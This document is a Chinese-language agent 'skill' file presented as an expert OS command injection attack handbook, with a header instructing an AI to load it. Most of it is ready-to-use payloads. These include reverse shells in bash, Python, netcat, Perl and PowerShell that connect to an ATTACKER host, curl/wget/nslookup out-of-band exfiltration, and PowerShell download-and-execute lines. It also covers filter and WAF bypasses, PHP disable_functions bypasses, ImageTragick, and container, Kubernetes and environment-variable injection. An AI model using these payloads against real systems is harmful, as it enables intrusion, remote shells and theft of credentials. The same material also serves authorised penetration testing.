---
name: cmdi-command-injection
description: >-
  命令注入攻击手册。当用户输入可能到达 shell 命令、进程执行、转换器、导入流水线或盲带外命令 sink 时使用。
---

# SKILL: OS 命令注入 — 专家攻击手册

> **AI LOAD INSTRUCTION**: 专家级命令注入技术。涵盖所有 shell 元字符、盲注入、基于时间的检测、OOB 外带、多语言（polyglot）payload 以及真实世界代码模式。基础模型会遗漏通过意外输入向量实现的隐蔽注入。

## 0. 相关路由

深入之前，你可以先加载：

- [upload insecure files](../upload-insecure-files/SKILL.md) 当 shell sink 属于更广泛的上传、导入或转换工作流时

### 首轮 payload 家族

| 上下文 | 起始 | 备用 |
|---|---|---|
| 通用 shell 分隔符 | `;id` | `&&id` |
| 带引号参数 | `";id;"` | `';id;'` |
| 盲打时序 | `;sleep 5` | `& timeout /T 5 /NOBREAK` |
| 命令替换 | `$(id)` | `` `id` `` |
| 带外 DNS | `;nslookup token.collab` | Windows `nslookup` 变体 |

```text
cat$IFS/etc/passwd
{cat,/etc/passwd}
%0aid
```

---

## 1. SHELL 元字符（注入操作符）

这些字符可以突破命令上下文并注入新命令：

| 元字符 | 行为 | 示例 |
|---|---|---|
| `;` | 无论前一条是否成功都执行第二条命令 | `dir; whoami` |
| `\|` | 将 stdout 管道传递给第二条命令 | `dir \| whoami` |
| `\|\|` | 仅当第一条失败时执行第二条 | `dir \|\| whoami` |
| `&` | 在后台执行第二条（或在 Windows 中顺序执行） | `dir & whoami` |
| `&&` | 仅当第一条成功时执行第二条 | `dir && whoami` |
| `$(cmd)` | 命令替换 | `echo $(whoami)` |
| `` `cmd` `` | 命令替换（反引号） | `` echo `whoami` `` |
| `>` | 将 stdout 重定向到文件 | `cmd > /tmp/out` |
| `>>` | 追加到文件 | `cmd >> /tmp/out` |
| `<` | 将文件作为 stdin 读取 | `cmd < /etc/passwd` |
| `%0a` | 换行字符（URL 编码） | `cmd%0awhoami` |
| `%0d%0a` | CRLF | 多命令注入 |

---

## 2. 常见易受攻击代码模式

### PHP
```php
$dir = $_GET['dir'];
$out = shell_exec("du -h /var/www/html/" . $dir);
// Inject: dir=../ ; cat /etc/passwd
// Inject: dir=../ $(cat /etc/passwd)

exec("ping -c 1 " . $ip);          // $ip = "127.0.0.1 && cat /etc/passwd"
system("convert " . $file);        // ImageMagick RCE
passthru("nslookup " . $host);     // $host = "x.com; id"
```

### Python
```python
import os
os.system("curl " + url)            # url = "x.com; id"
subprocess.call("ls " + path, shell=True)  # shell=True is the key vulnerability
os.popen("ping " + host)
```

### Node.js
```javascript
const { exec } = require('child_process');
exec('ping ' + req.query.host, ...);  // host = "x.com; id"
```

### Perl
```perl
$dir = param("dir");
$command = "du -h /var/www/html" . $dir;
system($command);
// Inject dir field: | cat /etc/passwd
```

### ASP (Classic)
```vb
szCMD = "type C:\logs\" & Request.Form("FileName")
Set oShell = Server.CreateObject("WScript.Shell")
oShell.Run szCMD
// Inject FileName: foo.txt & whoami > C:\inetpub\wwwroot\out.txt
```

---

## 3. 盲命令注入 — 检测

当响应不显示命令输出时：

### 基于时间的检测
```bash
# Linux:
; sleep 5
| sleep 5
$(sleep 5)
`sleep 5`
& sleep 5 &

# Windows:
& timeout /T 5 /NOBREAK
& ping -n 5 127.0.0.1
& waitfor /T 5 signal777
```
对比无 payload 与有 payload 的响应时间。延迟 5 秒以上 = 确认存在注入。

### 通过 DNS 的带外（OOB）
```bash
# Linux:
; nslookup BURP_COLLAB_HOST
; host `whoami`.BURP_COLLAB_HOST
$(nslookup $(whoami).BURP_COLLAB_HOST)

# Windows:
& nslookup BURP_COLLAB_HOST
& nslookup %USERNAME%.BURP_COLLAB_HOST
```

### 通过 HTTP 的带外（OOB）
```bash
# Linux:
; curl http://BURP_COLLAB_HOST/`whoami`
; wget http://BURP_COLLAB_HOST/$(id|base64)

# Windows:
& powershell -c "Invoke-WebRequest http://BURP_COLLAB_HOST/$(whoami)"
```

### 通过带外文件（OOB）
```bash
; id > /var/www/html/RANDOM_FILE.txt
# Then access: https://target.com/RANDOM_FILE.txt
```

---

## 4. 注入上下文变化

### 双引号字符串内
```bash
command "INJECT"
# Inject: " ; id ; "
# Result: command "" ; id ; ""
```

### 单引号字符串内
```bash
command 'INJECT'
# Inject: '; id;'
# Result: command ''; id;''
```

### 反引号执行内
```bash
output=`command INJECT`
# Inject: x`; id ;`
```

### 文件路径上下文
```bash
cat /var/log/INJECT
# Inject: ../../../etc/passwd (path traversal)
# Inject: access.log; id (command injection)
```

---

## 5. PAYLOAD 库

### 信息收集
```bash
; id                          # current user
; whoami                      # user name
; uname -a                    # OS info
; cat /etc/passwd             # user list
; cat /etc/shadow             # password hashes (if root)
; ls /home/                   # home directories
; env                         # environment variables (DB creds, API keys!)
; printenv                    # same
; cat /proc/1/environ         # process environment
; ifconfig                    # network interfaces
; cat /etc/hosts              # host entries
```

### 反弹 Shell（Linux）
```bash
# Bash:
; bash -i >& /dev/tcp/ATTACKER/4444 0>&1
; bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'

# Python:
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Netcat (with -e):
; nc ATTACKER 4444 -e /bin/bash

# Netcat (without -e / OpenBSD):
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER 4444 >/tmp/f

# Perl:
; perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### 反弹 Shell（Windows 通过 PowerShell）
```powershell
& powershell -NoP -NonI -W Hidden -Exec Bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"

& powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

---

## 6. 过滤器绕过技术

### 空格替代方案（当空格被过滤时）
```bash
cat</etc/passwd          # < instead of space
{cat,/etc/passwd}        # brace expansion
cat$IFS/etc/passwd       # $IFS variable (field separator)
X=$'\x20'&&cat${X}/etc/passwd  # hex encoded space
```

### 斜杠替代方案（当 `/` 被过滤时）
```bash
$'\057'etc$'\057'passwd  # octal representation
cat /???/???sec???        # glob expansion
```

### 通过变量拼接绕过关键字
```bash
a=c;b=at;c=/etc/passwd; $a$b $c   # 'cat /etc/passwd'
c=at;ca$c /etc/passwd              # cat
```

### 换行注入
```
cmd%0Aid%0Awhoami          # URL-encoded newlines
cmd$'\n'id$'\n'whoami      # literal newlines
```

---

## 7. 常见注入入口点

| 入口 | 示例 |
|---|---|
| 网络工具 | ping、nslookup、traceroute、whois 表单 |
| 文件转换 | 图片缩放、PDF 生成、格式转换 |
| 邮件发送器 | 发件人地址、通知邮件中的姓名字段 |
| 搜索/排序参数 | 传递给 grep、find、sort 命令 |
| 日志查看 | 传递给 tail、grep 命令 |
| 自定义脚本执行 | “运行测试”功能、CI/CD hook |
| DNS 查询功能 | 反向 DNS 查询、WHOIS 查询 |
| 备份/恢复功能 | 文件路径参数 |
| 归档处理 | zip/unzip、使用用户提供文件名的 tar |

---

## 8. 盲注入决策树

```
Found potential injection point?
├── Try basic: ; sleep 5
│   └── Response delays? → Confirmed blind injection
│       ├── Extract data via timing: if/then sleep
│       └── Use OOB: curl/nslookup to Collaborator
│
├── No delay observed?
│   ├── Try: | sleep 5
│   ├── Try: $(sleep 5)
│   ├── Try: ` sleep 5 `
│   ├── Try after URL encoding: %3B%20sleep%205
│   └── Try double encoding: %253B%2520sleep%25205
│
└── All blocked → check WEB APPLICATION LAYER
    Filter on input? → encode differently
    Filter on specific commands? → whitespace bypass, $IFS, glob
```

---

## 9. 高级 WAF 绕过技术

### 通配符展开

```bash
# Use ? and * to bypass keyword filters:
/???/??t /???/p??s??    # /bin/cat /etc/passwd
/???/???/????2 *.php     # /usr/bin/find2 *.php (approximate)

# Globbing for specific files:
cat /e?c/p?sswd
cat /e*c/p*d
```

### cat 替代命令（当 "cat" 被过滤时）

```bash
tac /etc/passwd          # reverse cat
nl /etc/passwd           # numbered lines
head /etc/passwd
tail /etc/passwd
more /etc/passwd
less /etc/passwd
sort /etc/passwd
uniq /etc/passwd
rev /etc/passwd | rev
xxd /etc/passwd
strings /etc/passwd
od -c /etc/passwd
base64 /etc/passwd       # then decode offline
```

### 注释插入（PHP 特有）

```bash
# Insert comments within function names to bypass WAF:
sys/*x*/tem('id')        # PHP ignores /* */ in some eval contexts
# Note: this works with eval() and similar PHP dynamic calls
```

### XOR 字符串构造（PHP）

```php
# Build function names from XOR of printable characters:
$_=('%01'^'`').('%13'^'`').('%13'^'`').('%05'^'`').('%12'^'`').('%14'^'`');
# Produces: "assert"
$_('%13%19%13%14%05%0d'|'%60%60%60%60%60%60');
# Evaluates: assert("system")
```

### Base64/ROT13 编码

```php
# Encode payload, decode at runtime:
base64_decode('c3lzdGVt')('id');     # system('id')
str_rot13('flfgrz')('id');           # system → flfgrz via ROT13
```

### chr() 拼接

```php
# Build strings character by character:
chr(115).chr(121).chr(115).chr(116).chr(101).chr(109)  # "system"
```

### 美元符号变量技巧

```bash
# $IFS (Internal Field Separator) as space:
cat$IFS/etc/passwd
cat${IFS}/etc/passwd

# Unset variables expand to empty:
c${x}at /etc/passwd      # $x is unset → "cat"
```

---

## 10. PHP disable_functions 绕过路径

当 `system()`、`exec()`、`shell_exec()`、`passthru()`、`popen()`、`proc_open()` 全部被禁用时：

### 路径 1：LD_PRELOAD + mail()/putenv()

```php
// 1. Upload shared object (.so) that hooks a libc function
// 2. Set LD_PRELOAD to point to it
putenv("LD_PRELOAD=/tmp/evil.so");
// 3. Trigger external process (mail() calls sendmail)
mail("a@b.com", "", "");
// The .so's constructor runs with shell access
```

### 路径 2：Shellshock（CVE-2014-6271）

```php
// If bash is vulnerable to Shellshock:
putenv("PHP_LOL=() { :; }; /usr/bin/id > /tmp/out");
mail("a@b.com", "", "");
// Bash processes the function definition and runs the trailing command
```

### 路径 3：Apache mod_cgi + .htaccess

```php
// Write .htaccess enabling CGI:
file_put_contents('/var/www/html/.htaccess', 'Options +ExecCGI\nAddHandler cgi-script .sh');
// Write CGI script:
file_put_contents('/var/www/html/cmd.sh', "#!/bin/bash\necho Content-type: text/html\necho\n$1");
chmod('/var/www/html/cmd.sh', 0755);
// Access: /cmd.sh?id
```

### 路径 4：PHP-FPM / FastCGI

```php
// If PHP-FPM socket is accessible (/var/run/php-fpm.sock or port 9000):
// Send crafted FastCGI request to execute arbitrary PHP with different php.ini
// Tool: https://github.com/neex/phuip-fpizdam
// Override: PHP_VALUE=auto_prepend_file=/tmp/shell.php
```

### 路径 5：COM 对象（Windows）

```php
// Windows only, if COM extension enabled:
$wsh = new COM('WScript.Shell');
$exec = $wsh->Run('cmd /c whoami > C:\inetpub\wwwroot\out.txt', 0, true);
```

### 路径 6：ImageMagick Delegate（CVE-2016-3714 "ImageTragick"）

```php
// If ImageMagick processes user-uploaded images:
// Upload SVG/MVG with embedded command:
// Content of exploit.svg:
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id > /tmp/pwned")'
pop graphic-context
```

**另可考虑（概要）：** 通过 `php://filter/convert.iconv` 的 iconv（CVE-2024-2961）；当扩展启用时的 FFI（`FFI::cdef` + `libc`）。

---

## 11. 组件级命令注入

### ImageMagick Delegate 滥用

```
# MVG format with shell command in URL:
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'https://127.0.0.1/x.php?x=`id > /tmp/out`'
pop graphic-context

# Or via filename: convert '|id' out.png
```

### FFmpeg（HLS/concat 协议）

```
# SSRF/LFI via m3u8 playlist:
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:http://attacker.com/header.txt|file:///etc/passwd
#EXT-X-ENDLIST

# Upload as .m3u8, FFmpeg processes and may leak file contents in output
```

### Elasticsearch Groovy 脚本（5.x 之前）

```json
POST /_search
{
  "query": { "match_all": {} },
  "script_fields": {
    "cmd": {
      "script": "Runtime rt = Runtime.getRuntime(); rt.exec('id')"
    }
  }
}
```

### Ping/Traceroute/NSLookup 诊断页面

```
# Classic injection point in network diagnostic features:
# Input: 127.0.0.1; id
# Input: 127.0.0.1 && cat /etc/passwd
# Input: `id`.attacker.com (DNS exfil via backtick)
# These features directly call OS commands with user input
```

**其他 sink（速查）：** PDF 生成器（使用用户 HTML 的 wkhtmltopdf / WeasyPrint）；Git 封装（`git clone` URL / hook）。

---

## 12. Windows cmd.exe 与 PowerShell 注入矩阵

| 特性 | cmd.exe | PowerShell |
|---------|---------|------------|
| **命令分隔符** | `&`, `&&`, `\|\|`, `;`（有限） | `;`, `\|`, `&`（调用操作符） |
| **变量展开** | `%VARIABLE%`, `!VAR!`（延迟） | `$env:VARIABLE`, `$Variable` |
| **转义字符** | `^`（caret） | `` ` ``（反引号） |
| **命令替换** | `FOR /F` 循环 | `$()` 子表达式 |
| **编码执行** | N/A | `-EncodedCommand`（base64 UTF-16LE） |
| **管道** | `\|`（仅 stdout） | `\|`（对象，而非文本） |
| **注释** | `REM`, `::` | `#` |
| **字符串引号** | 仅 `"double"` | `"double"`、`'single'`（不展开） |

### cmd.exe 专用 payload

```batch
REM Command chaining
dir & whoami
dir && whoami
dir || whoami

REM Caret escape to bypass keyword filters
w^h^o^a^m^i
n^e^t u^s^e^r

REM Variable expansion injection
set CMD=whoami
%CMD%

REM Environment variable exfiltration via DNS
nslookup %USERNAME%.attacker.com
nslookup %COMPUTERNAME%.attacker.com

REM Delayed expansion (when !var! is enabled)
cmd /V:ON /C "set x=whoami&!x!"
```

### PowerShell 专用 payload

```powershell
# Semicolon separator
Get-Process; whoami

# Subexpression
"$(whoami)"
Write-Output $(hostname)

# Base64 encoded command (UTF-16LE)
powershell -EncodedCommand dwBoAG8AYQBtAGkA
# Decodes to: whoami

# Invoke-Expression obfuscation
$a='who';$b='ami';iex "$a$b"
& (gcm *ke-*) "whoami"

# Download and execute
IEX (New-Object Net.WebClient).DownloadString('http://attacker/payload.ps1')
IEX (iwr http://attacker/payload.ps1 -UseBasicParsing).Content

# Constrained Language Mode bypass (if available)
powershell -Version 2 -Command "whoami"
```

### 跨平台 payload 差异

| 目标 | 时间延迟 | DNS 外带 | 文件读取 |
|--------|-----------|-----------|-----------|
| Linux/macOS | `sleep 5` | `nslookup $(whoami).atk.com` | `cat /etc/passwd` |
| cmd.exe | `timeout /T 5 /NOBREAK` | `nslookup %USERNAME%.atk.com` | `type C:\Windows\win.ini` |
| PowerShell | `Start-Sleep 5` | `nslookup $(whoami).atk.com` | `Get-Content C:\Windows\win.ini` |

### 检测优先的多语言（polyglot）payload

```text
;sleep${IFS}5;#&timeout /T 5 /NOBREAK&#
```

在 sh/bash/cmd 上下文中都有效 — 总有一个分隔符会生效。

---

## 13. 容器 / K8S EXEC 注入

### kubectl exec 注入

当 Web 应用使用用户输入构造 `kubectl exec` 命令时：

```text
# Vulnerable pattern
kubectl exec $POD_NAME -- /bin/sh -c "echo $USER_INPUT"

# Injection via pod name
POD_NAME="mypod -- /bin/sh -c whoami #"
→ kubectl exec mypod -- /bin/sh -c whoami # -- /bin/sh -c "echo ..."

# Injection via user input in command
USER_INPUT='"; cat /etc/passwd; echo "'
→ kubectl exec pod -- /bin/sh -c "echo ""; cat /etc/passwd; echo """
```

### Docker exec 注入

```text
# Vulnerable web admin panel
docker exec $CONTAINER_NAME $COMMAND

# Injection via container name
CONTAINER_NAME="web_app -u root web_app"
→ docker exec web_app -u root web_app $COMMAND  (runs as root)

# Injection via command argument
COMMAND="status; cat /etc/shadow"
→ docker exec container /bin/sh -c "status; cat /etc/shadow"
```

### 容器运行时 API（未认证）

```text
# Docker socket exposed (2375/2376 or /var/run/docker.sock)
POST /containers/create HTTP/1.1
{"Image":"alpine","Cmd":["/bin/sh","-c","cat /host/etc/shadow"],"Binds":["/:/host"]}

# Then start + exec
POST /containers/{id}/start
POST /containers/{id}/exec {"Cmd":["cat","/host/etc/shadow"]}

# Kubernetes API (6443/8443 unauthenticated)
POST /api/v1/namespaces/default/pods/{name}/exec?command=whoami&stdout=true
```

### 需关注的 sink

| 组件 | 注入向量 |
|-----------|-----------------|
| CI/CD 流水线（Jenkins、GitLab CI） | 构建步骤参数、环境变量 |
| Kubernetes CronJob | 来自用户定义调度的 `.spec.containers[].command` |
| Helm chart values | `values.yaml` 通过 `{{ }}` 模板化到 pod spec 中 |
| 容器编排 UI | Portainer、Rancher 等中的“运行命令”功能 |

---

## 14. 环境变量注入

当应用允许设置或影响环境变量时，有几个变量具有 **隐式执行** 语义：

### Linux / Unix

| 变量 | 影响 | 利用方式 |
|----------|--------|-------------|
| `LD_PRELOAD` | 在任何共享库之前加载；constructor 在进程启动时运行 | `putenv("LD_PRELOAD=/tmp/evil.so"); mail("a@b","","");` |
| `LD_LIBRARY_PATH` | 覆盖库搜索路径 | 将恶意 `libc.so.6` 放入可控目录 |
| `BASH_ENV` | 非交互式 bash 启动时执行 | `BASH_ENV=/tmp/evil.sh` → 任何 `system()` / `popen()` 调用都会 source 它 |
| `ENV` | 对 POSIX `sh` 等同于 BASH_ENV | `ENV=/tmp/evil.sh` |
| `PROMPT_COMMAND` | 每次交互式提示符前执行 | `PROMPT_COMMAND="curl http://atk.com/$(whoami)"` |
| `PS1` | 提示符字符串，在 bash 中支持 `$()` 展开 | `PS1='$(cat /etc/passwd > /tmp/out) \$ '` |
| `PYTHONSTARTUP` | 解释器启动时执行的 Python 脚本 | 注入恶意 `.py` 文件路径 |
| `PERL5OPT` | 传递给每次 Perl 调用的选项 | `PERL5OPT='-Mbase;system("id")'` |
| `NODE_OPTIONS` | 传递给每次 Node.js 调用的选项 | `NODE_OPTIONS='--require /tmp/evil.js'` |
| `RUBYOPT` | 给 Ruby 的选项 | `RUBYOPT='-r/tmp/evil.rb'` |

### Windows

| 变量 | 影响 |
|----------|--------|
| `COMSPEC` | 命令解释器路径；`system()` 调用使用它 | 设置为恶意可执行文件 |
| `PATH` | 命令解析顺序；将恶意二进制放在路径更靠前的位置 | DLL/EXE 搜索顺序劫持 |
| `PSModulePath` | PowerShell 从这些路径自动加载模块 | 放置恶意模块 |

### 攻击场景

**PHP `putenv()` + `mail()`**：
```php
// When putenv() is not disabled and mail() is available:
putenv("LD_PRELOAD=/tmp/evil.so");
mail("a@b.com","","","");
// mail() invokes sendmail → loads evil.so → constructor executes arbitrary code
```

**通过环境变量的 Git hook 注入**：
```bash
# GIT_DIR / GIT_WORK_TREE manipulation
GIT_DIR=/tmp/evil_repo/.git git status
# If hooks exist in the controlled repo, they execute
```

**Node.js `--require` 注入**：
```bash
NODE_OPTIONS="--require=/tmp/reverse_shell.js" node /app/server.js
# reverse_shell.js is loaded before server.js
```
